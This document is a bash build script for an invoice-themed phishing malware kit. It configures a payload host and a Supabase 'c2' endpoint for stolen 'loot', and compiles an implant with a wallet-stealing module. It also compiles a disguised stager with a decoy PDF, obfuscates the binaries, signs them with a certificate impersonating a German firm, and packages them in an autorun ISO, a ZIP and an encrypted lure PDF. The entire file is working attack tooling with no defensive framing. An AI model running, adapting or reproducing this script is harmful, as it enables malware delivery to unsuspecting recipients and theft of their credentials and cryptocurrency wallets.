#!/usr/bin/env bash
# Builds the PDF dropper bundle into bundle/. Render serves it; nothing is
# uploaded - Supabase only receives loot.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT"

CONFIG="${CONFIG:-config.env}"
if [ ! -f "$CONFIG" ]; then
  echo "!! missing $CONFIG - run: cp config.env.example config.env" >&2
  exit 1
fi
# shellcheck disable=SC1090
set -a; . "$CONFIG"; set +a

: "${GO_URL:?GO_URL not set - the portal host that serves the payload}"
: "${PAGE_KEY:?PAGE_KEY not set - gates every portal route}"
: "${SUPABASE_URL:?SUPABASE_URL not set - loot ingest}"
: "${SUPABASE_KEY:?SUPABASE_KEY not set}"
: "${DROP_KEY:?DROP_KEY not set}"
: "${PDFPW:?PDFPW not set}"
: "${COMPANY:?COMPANY not set}"

DIST="${DIST:-bundle}"
OUT="$DIST/Invoice_0412_signed.pdf"
BASE="${GO_URL%/}"                            # payload host
UP="${SUPABASE_URL%/}/functions/v1/c2"        # loot ingest

need() { command -v "$1" >/dev/null 2>&1 || { echo "!! missing $1" >&2; exit 1; }; }
need python3; need openssl; need qpdf; need genisoimage

CSC="${CSC:-csc}"
command -v "$CSC" >/dev/null 2>&1 || { echo "!! no C# compiler (mono-devel)" >&2; exit 1; }

rm -rf build stage
mkdir -p build stage "$DIST"

echo "[1/11] config"
python3 - "$BASE" "$UP" "$PAGE_KEY" "$SUPABASE_KEY" "$DROP_KEY" <<'PY'
import sys
base, up, page, pub, key = sys.argv[1:6]
s = open("src/config.cs").read()
for tok, val in (("@@BASE@@", base), ("@@UP@@", up), ("@@PAGE@@", page),
                 ("@@PUB@@", pub), ("@@KEY@@", key)):
    s = s.replace(tok, val)
open("build/config.cs", "w").write(s)
PY
grep -q '@@' build/config.cs && { echo "!! unsubstituted placeholder in config" >&2; exit 1; }

echo "[2/11] certificate"
if [ ! -f cert.pem ] || [ ! -f key.pem ]; then
  openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 730 -nodes \
    -subj "/C=DE/O=$COMPANY/CN=$COMPANY/emailAddress=buchhaltung@acme-industrial.de"
fi
openssl pkcs12 -export -out cert.pfx -inkey key.pem -in cert.pem -passout "pass:$PDFPW" >/dev/null 2>&1 || true

echo "[3/11] sqlite"
if [ ! -f build/System.Data.SQLite.dll ]; then
  curl -fsSL -o build/sqlite.nupkg "https://www.nuget.org/api/v2/package/System.Data.SQLite.Core/1.0.119"
  mkdir -p build/sqlite
  unzip -oq build/sqlite.nupkg -d build/sqlite
  find build/sqlite -name System.Data.SQLite.dll -exec cp {} build/ \;
  find build/sqlite -path "*x64*" -name SQLite.Interop.dll -exec cp {} build/ \;
fi
[ -f build/System.Data.SQLite.dll ] || { echo "!! sqlite fetch failed" >&2; exit 1; }
[ -f build/SQLite.Interop.dll ] || { echo "!! interop fetch failed" >&2; exit 1; }

echo "[4/11] decoy"
python3 src/decoy.py build/decoy.pdf

echo "[5/11] compile"
REFS="/r:build/System.Data.SQLite.dll"
GZ="/r:System.IO.Compression.dll /r:System.IO.Compression.FileSystem.dll"

$CSC /nologo /optimize /target:exe $REFS $GZ \
  /out:build/implant.dll src/config.cs src/implant.cs src/wallets.cs
$CSC /nologo /optimize /target:exe $GZ /out:build/setup.exe src/config.cs src/setup.cs

ICON=""
[ -f app.ico ] && ICON="/win32icon:app.ico"

$CSC /nologo /optimize /target:winexe /r:System.Management.dll $GZ $ICON \
  /resource:build/decoy.pdf,decoy.pdf \
  /resource:build/SQLite.Interop.dll,interop.dll \
  /out:build/Invoice_2026.exe src/config.cs src/stager.cs

echo "[6/11] obfuscate"
if [ "${SKIP_CONFUSER:-0}" = "1" ]; then
  echo "    skipped"
elif command -v ConfuserEx.CLI.exe >/dev/null 2>&1; then
  ConfuserEx.CLI.exe -n src/build.crproj || echo "    !! confuser failed, continuing un-obfuscated"
else
  echo "    !! ConfuserEx.CLI.exe not on PATH, continuing un-obfuscated"
fi

echo "[7/11] sign"
if [ "${SKIP_SIGN:-0}" = "1" ]; then
  echo "    skipped"
elif command -v osslsigncode >/dev/null 2>&1; then
  for f in build/Invoice_2026.exe build/setup.exe; do
    [ -f "$f" ] || continue
    osslsigncode sign -certs cert.pem -key key.pem -n "$COMPANY" \
      -i "https://acme-industrial.de" -h sha256 -ts "http://timestamp.digicert.com" \
      -in "$f" -out "$f.tmp" && mv "$f.tmp" "$f"
  done
else
  echo "    !! osslsigncode not installed, skipped"
fi

echo "[8/11] iso"
cp build/Invoice_2026.exe build/setup.exe build/System.Data.SQLite.dll stage/
cp build/decoy.pdf stage/Invoice_2026.pdf
printf '[autorun]\r\nshellexecute=Invoice_2026.exe\r\nlabel=INVOICE_0412\r\nicon=Invoice_2026.exe\r\n' > stage/autorun.inf
genisoimage -quiet -V "INVOICE_0412" -J -R -udf -o build/invoice.iso stage/

echo "[9/11] zip fallback"
python3 - <<'PY'
import zipfile
with zipfile.ZipFile("build/Invoice_2026.zip", "w", zipfile.ZIP_STORED) as z:
    z.write("build/invoice.iso", "Invoice_2026.iso")
    z.write("build/Invoice_2026.exe", "Invoice_2026.exe")
PY

echo "[10/11] pdf"
PDFLINK="$BASE/d/zip?k=$PAGE_KEY"

python3 src/pdf_dropper.py build/invoice.iso "Invoice_2026.iso" \
  "$PDFLINK" build/Invoice_2026.zip build/raw.pdf
qpdf --encrypt "" "$PDFPW" 256 --stream-data=compress -- build/raw.pdf build/enc.pdf
qpdf --certify build/enc.pdf -- "$OUT"

echo "[11/11] dist"
cp build/invoice.iso "$DIST/Invoice_2026.iso"
cp build/Invoice_2026.zip "$DIST/Invoice_2026.zip"
cp build/implant.dll "$DIST/p.bin"
cp build/setup.exe "$DIST/setup.bin"
printf 'off=0\nhard=0\np=/p\ns=/s\n' > "$DIST/cfg"
( cd "$DIST" && rm -f SHA256SUMS && \
  sha256sum Invoice_2026.iso Invoice_2026.zip Invoice_0412_signed.pdf p.bin setup.bin cfg > SHA256SUMS )

echo
echo "verify:"
qpdf --show-encryption "$OUT" | head -3
ls -lh "$DIST"
cat "$DIST/SHA256SUMS"
echo
echo "  page    $PDFLINK"
echo "  payload $BASE/p?k=$PAGE_KEY"
echo "  cfg     $BASE/cfg?k=$PAGE_KEY"
